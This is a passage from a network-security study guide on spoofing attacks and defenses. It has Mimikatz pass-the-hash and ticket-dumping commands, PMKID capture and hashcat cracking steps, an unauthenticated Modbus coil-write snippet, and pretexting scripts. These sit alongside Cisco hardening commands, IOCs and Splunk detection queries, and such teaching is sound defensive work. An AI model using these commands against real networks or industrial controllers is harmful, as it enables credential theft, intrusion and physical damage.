# Using Mimikatz (on a Windows attacker/pivot)
sekurlsa::pth /user:Administrator /domain:DOMAIN /ntlm:HASH /run:cmd.exe
```

### Pass the Ticket (Kerberos)

Steal a Kerberos TGT or service ticket from memory, inject it into your session.

```bash
# Dump tickets from LSASS memory
mimikatz# sekurlsa::tickets /export

# Inject a ticket
mimikatz# kerberos::ptt ticket.kirbi

# Now use the ticket
klist   # verify ticket is loaded
dir \\SERVER\share   # access with stolen identity
```

### Defense

- Credential Guard (Windows 10+): isolated LSASS using virtualization
- Local Administrator Password Solution (LAPS): unique local admin passwords
- Tiered admin model (don't use domain admin for daily work)
- Disable NTLMv1, enforce NTLMv2 or Kerberos only
- Privileged Access Workstations (PAW)

---

## Gap 8 — Wireless Attacks: PMKID Attack & WPA3 Downgrade

### PMKID Attack (WPA2 — no client needed)

Traditional WPA2 cracking required capturing a 4-way EAPOL handshake (needing a client to
connect). The PMKID attack (discovered 2018) extracts a crackable value directly from the
AP — no client needed.

```bash
# Step 1: capture PMKID from AP
hcxdumptool -i wlan0mon -o capture.pcapng --enable_status=1

# Step 2: convert to hashcat format
hcxpcapngtool -o hash.hc22000 capture.pcapng

# Step 3: crack offline
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt
```

### WPA3 Dragonblood (Downgrade + Side Channel)

WPA3-Personal uses SAE (Simultaneous Authentication of Equals) instead of PSK. The
Dragonblood vulnerabilities (2019) showed:
- Downgrade attack: force clients to WPA2 by advertising a fake WPA2-only AP
- Side-channel: timing/cache attacks leak SAE commit messages, enabling offline dict attack

**Defense:** WPA3-only mode (no WPA2 transition mode), patch firmware.

---

## Gap 9 — Social Engineering & Pretexting (The Human Layer)

The `network_security_engineer.md` calls this "Layer 8" — the human element. Every
spoofing technique has a social engineering variant that bypasses all technical controls.

### Vishing (Voice Phishing)

Attacker calls impersonating IT helpdesk, bank, IRS, or vendor. Caller ID is spoofed
(see Caller ID Spoofing). Goal: credential reset, wire transfer, MFA bypass.

**AI escalation:** Real-time voice cloning (ElevenLabs, VALL-E) can clone a voice from
3 seconds of audio. Executive impersonation scams are increasingly AI-generated.

### Smishing (SMS Phishing)

SMS sender ID can be spoofed (originator field). "Your bank account is locked — click here."

### Pretexting

Fabricating a scenario to build trust before the ask:
- "I'm from the network team, we're doing maintenance on your switch port tonight — I'll need your credentials to verify the config"
- "This is Microsoft support, we've detected a virus on your machine"

### Defense (human layer)

- Security awareness training with simulated phishing (GoPhish)
- Call-back verification procedures for credential resets
- Out-of-band confirmation for wire transfers
- MFA that is phishing-resistant (FIDO2 / hardware key, not SMS or TOTP)

---

## Gap 10 — OT / SCADA Spoofing (from the Industrial Track)

Your `002-CCNA-Industrial-OT-SCADA` directory covers this — it links to `the_art_of_invisible.md`
implicitly. Industrial protocols have almost no authentication, making spoofing trivially easy
and physically dangerous.

### Modbus TCP Spoofing

Modbus has no authentication. Any host on the network can send Modbus commands.

```python
from pymodbus.client import ModbusTcpClient

# Spoof a command to a PLC — write to coil 0 (could open a valve, trip a breaker)
client = ModbusTcpClient('192.168.1.100')
client.connect()
client.write_coil(0, True)   # no auth required
client.close()
```

### DNP3 Spoofing

DNP3 (used in power grid SCADA) has optional authentication (Secure Authentication v5)
that most deployments don't enable. Spoofed DNP3 commands can:
- Change setpoints on RTUs
- Trip circuit breakers
- Falsify sensor readings (the Stuxnet technique — spoof sensor data back to the HMI
  while issuing destructive commands to the PLC)

### Real-world impact

| Incident | Technique | Impact |
|---|---|---|
| Stuxnet (2010) | Spoofed sensor readings to HMI | Destroyed ~1,000 Iranian uranium centrifuges |
| Ukraine Power Grid (2015) | Spoofed SCADA commands via spearphish | 230,000 customers lost power |
| Oldsmar Water Plant (2021) | Remote access hijack, spoofed operator | NaOH raised to dangerous level |

### Defense (OT)

- Purdue Model segmentation (OT network isolated from IT)
- Cisco Cyber Vision (passive OT traffic inspection — no active probes)
- Unidirectional gateways (data diodes) between IT and OT
- Protocol allow-listing on industrial firewalls (only specific Modbus function codes)
- Never put PLCs/RTUs directly on a routed network

---

## Gap 11 — Cisco-Specific Spoofing Defenses (CLI Reference)

The spoofing file covers attacks well but lacks the Cisco CLI that stops them. This maps
each attack to the exact IOS/IOS-XE commands from `complete-cyber.md` and `advance-cisco.md`.

### DHCP Snooping (stops Rogue DHCP + DHCP Starvation)

```
! Enable globally
Switch(config)# ip dhcp snooping
Switch(config)# ip dhcp snooping vlan 10,20,30

! Mark only the uplink to the real DHCP server as trusted
Switch(config-if)# ip dhcp snooping trust

! Limit DHCP rate on access ports (stops starvation)
Switch(config-if)# ip dhcp snooping limit rate 10

! Verify
Switch# show ip dhcp snooping binding
Switch# show ip dhcp snooping statistics
```

### Dynamic ARP Inspection (stops ARP Spoofing)

```
! DAI uses the DHCP snooping binding table — enable snooping first
Switch(config)# ip arp inspection vlan 10,20,30

! Trust the uplink (ARP from the router is always legitimate)
Switch(config-if)# ip arp inspection trust

! Rate-limit ARP on access ports
Switch(config-if)# ip arp inspection limit rate 100

! Verify
Switch# show ip arp inspection vlan 10
Switch# show ip arp inspection statistics
```

### IP Source Guard (stops IP Spoofing at L2)

```
! Requires DHCP snooping binding table
Switch(config-if)# ip verify source

! Restrict both IP and MAC (tighter)
Switch(config-if)# ip verify source port-security

! Verify
Switch# show ip verify source
```

### uRPF — Unicast Reverse Path Forwarding (stops IP Spoofing at L3)

```
! Strict mode — source IP must be reachable via the same interface it arrived on
Router(config-if)# ip verify unicast source reachable-via rx

! Loose mode — source IP just needs to be in the routing table (better for asymmetric)
Router(config-if)# ip verify unicast source reachable-via any

! Verify
Router# show ip interface GigabitEthernet 0/0 | include verify
```

### BPDU Guard + Root Guard (stops STP attacks)

```
! BPDU Guard: shut down port if BPDU received (access ports only)
Switch(config-if)# spanning-tree bpduguard enable

! Global default for all PortFast ports
Switch(config)# spanning-tree portfast bpduguard default

! Root Guard: prevent port from becoming root bridge uplink
Switch(config-if)# spanning-tree guard root

! Verify
Switch# show spanning-tree inconsistentports
Switch# show spanning-tree detail | include BPDU
```

### RA Guard (stops Rogue Router Advertisements — IPv6)

```
! Define RA Guard policy
Switch(config)# ipv6 nd raguard policy RAGUARD
Switch(config-nd-raguard)# device-role host
Switch(config-nd-raguard)# exit

! Apply to access ports
Switch(config-if)# ipv6 nd raguard attach-policy RAGUARD

! Verify
Switch# show ipv6 nd raguard policy RAGUARD
```

### 802.11w — Management Frame Protection (stops Deauth attacks)

```
! On Cisco WLC (AireOS)
(Cisco Controller) > config wlan security wpa akm 802.1x enable <wlan-id>
(Cisco Controller) > config wlan mfp client enable <wlan-id>
(Cisco Controller) > config wlan mfp infrastructure enable

! Verify
(Cisco Controller) > show wlan <wlan-id> | include MFP
```

---

## Gap 12 — Covert Channels & Steganography

Beyond protocol-based tunneling, attackers hide data inside normal-looking traffic.

### Protocol Field Abuse

| Field | Abuse | Tool |
|---|---|---|
| IP ID field | 16-bit counter — encode data 16 bits at a time | Custom Scapy |
| TCP ISN | 32-bit initial sequence number — leak data in handshakes | Ncovert |
| ICMP payload | Arbitrary data in echo request | ptunnel, Scapy |
| HTTP User-Agent | Encode C2 commands as browser strings | Empire, Cobalt Strike malleable C2 |
| DNS TXT records | Arbitrary data in legitimate-looking DNS responses | dnscat2 |

### Timing Channels

Encode bits in the inter-packet delay:
- Bit 1 = send packet after 100ms delay
- Bit 0 = send packet after 10ms delay
Completely invisible to content inspection.

**Detection:** Network behavior analytics (NBA) — ML models on traffic timing, not content.

---

## Gap 13 — Threat Intelligence & IOCs for Spoofing Attacks

Connecting this file to the SOC/threat hunting content in `network_security_engineer.md`
Section 11–12.

### Indicators of Compromise (IOCs) for each attack

| Attack | Network IOC | Host IOC |
|---|---|---|
| ARP Spoofing | Duplicate IP in ARP table, ARP reply rate spike | arpwatch alert, XArp alert |
| DNS Spoofing | TTL anomaly, response from wrong server IP | DNS resolver cache mismatch |
| DHCP Starvation | DHCP pool exhausted, mass DISCOVER from many MACs | — |
| Evil Twin | Known SSID on unexpected BSSID/channel | Client roaming to unexpected AP |
| Email Spoofing | DMARC fail in mail headers, SPF softfail | Phishing link in email body |
| LLMNR Poisoning | LLMNR traffic on the wire (should be near-zero) | Responder hash capture in SIEM |
| DNS Tunneling | High subdomain entropy, long query labels, NXdomain storm | DNS process making unusual outbound |
| Pass the Hash | Lateral SMB from workstation to workstation | LSASS memory access, 4624 logon type 3 |

### SIEM Detection Queries (Splunk SPL examples)

```spl
| ARP Spoofing — multiple MACs for same IP
index=netflow OR index=dhcp
| stats dc(mac) as mac_count by src_ip
| where mac_count > 1

| DNS Tunneling — long query labels
index=dns
| eval label_len=len(query)
| where label_len > 50
| stats count by src_ip, query

| LLMNR on the wire
index=network dest_port=5355 OR dest_port=137
| stats count by src_ip, dest_port

| NTLM relay attempt — workstation authenticating to workstation
index=windows EventCode=4624 Logon_Type=3
| where src_ip != domain_controller_ip
| stats count by src_ip, dest_ip
```

---

## Gap 14 — Wireless Security: WPA Enterprise + Certificate Pinning

The wireless section covers WPA2-Personal attacks well. What's missing is **WPA2/WPA3-
Enterprise** and why it defeats most wireless spoofing.

### WPA2-Enterprise (802.1X + RADIUS) — Why Evil Twin fails

With WPA2-Enterprise, the client authenticates to the network with a certificate (EAP-TLS)
or credentials checked against a RADIUS server. Crucially, the **client also validates the
RADIUS server's certificate** — so an Evil Twin AP that lacks the legitimate RADIUS cert
causes the client to reject the connection.

```
Client → AP → RADIUS server
Client checks: "Is this RADIUS cert signed by my trusted CA?"
Evil Twin → Attacker's fake RADIUS
Client checks: cert → not trusted → refuses to connect → Evil Twin fails
```

**Requirement:** EAP method must be EAP-TLS or PEAP with server certificate validation
enabled on the supplicant. Many deployments disable cert validation — defeating the protection.

### Certificate Pinning (mobile apps)

An app that pins the server's certificate will reject any proxy's cert — even a CA-trusted
one. Used to defeat SSLstrip / corporate proxies / MitM inspection.

```python
# Python requests with cert pinning
import requests
response = requests.get(
    'https://api.example.com',
    verify='/path/to/pinned-cert.pem'   # only trust this exact cert/CA
)
```

---

## Logical Study Order — How This File Connects to the Full Library

```
START HERE: the_art_of_invisible.md
  → Understand what spoofing is at every OSI layer
  → Understand attack chains (kill chain, MITRE ATT&CK)

THEN: osi-attacks-map.md  (complete-cisco/ccna-small-lab/resources/)
  → Same 7-layer view but includes every non-spoofing attack at each layer
  → Adds web hacking (OWASP Top 10, SQLi, XSS, SSRF) at Layer 7

THEN: network_security_engineer.md  (resources/)
  → Defense-in-depth architecture that answers every attack above
  → Cisco CLI for every control: DAI, DHCP snooping, uRPF, CoPP, ACLs, ZBF

THEN: kali-logical-order/Metasploit-logial-order.md
  → How an attacker executes exploitation after reconnaissance
  → Post-exploitation: Meterpreter, pivoting (which uses spoofing concepts)

THEN: kali-logical-order/aircrack-ng-logical-order.md
  → Full wireless attack methodology
  → Handshake capture, PMKID, WPA cracking, Evil Twin with hostapd

THEN: 004-CCNP-Security-Theory/ trilogy
  → Enterprise-scale defenses: ASA, Firepower (FTD), IKEv2, AnyConnect, ISE
  → How to build a network where these attacks are systematically blocked

THEN: 005-CCNP-Security-Network-Labs/
  → Actually configure every defense in GNS3/CML

THEN: 002-CCNA-Industrial-OT-SCADA/
  → Same attacks but against industrial protocols (Modbus, DNP3)
  → Stakes are physical — pumps, breakers, centrifuges

THEN: 008-Network-Automation/
  → Automate the detection and response with Python, Ansible, pyATS
  → Security automation: auto-quarantine a port when DAI drops ARP spoofing
```

---

## Quick Reference: Tools Used in This File

| Tool | Purpose | Install |
|---|---|---|
| `arpspoof` | ARP spoofing (classic) | `apt install dsniff` |
| `bettercap` | ARP + DNS spoof + HTTP proxy MitM | `apt install bettercap` |
| `scapy` | Craft any packet (Python) | `pip install scapy` |
| `dnschef` | DNS proxy / redirect | `pip install dnschef` |
| `responder` | LLMNR/NBT-NS poisoning | `apt install responder` |
| `ntlmrelayx` | NTLM relay (Impacket) | `pip install impacket` |
| `hostapd` | Rogue AP / Evil Twin | `apt install hostapd` |
| `dnsmasq` | DHCP + DNS for rogue AP | `apt install dnsmasq` |
| `aircrack-ng` suite | Full wireless audit | `apt install aircrack-ng` |
| `hcxdumptool` | PMKID capture (WPA2 no-client) | `apt install hcxdumptool` |
| `hashcat` | Offline password cracking | `apt install hashcat` |
| `sslstrip` | HTTPS downgrade | `pip install sslstrip` |
| `mitmproxy` | Interactive HTTPS MitM proxy | `apt install mitmproxy` |
| `yersinia` | L2 protocol attacks (STP, DHCP, DTP) | `apt install yersinia` |
| `iodine` | DNS tunneling | `apt install iodine` |
| `dnscat2` | C2 over DNS | GitHub: iagox86/dnscat2 |
| `crackmapexec` | PtH / lateral movement | `apt install crackmapexec` |
| `impacket` | PtH, Kerberos, NTLM relay, SMB | `pip install impacket` |
| `fake_router6` | Rogue IPv6 RA | `apt install thc-ipv6` |
| `swaks` | Test email spoofing | `apt install swaks` |
| `GoPhish` | Phishing simulation platform | github.com/gophish/gophish |
| `pymodbus` | Modbus TCP client/spoofing | `pip install pymodbus` |
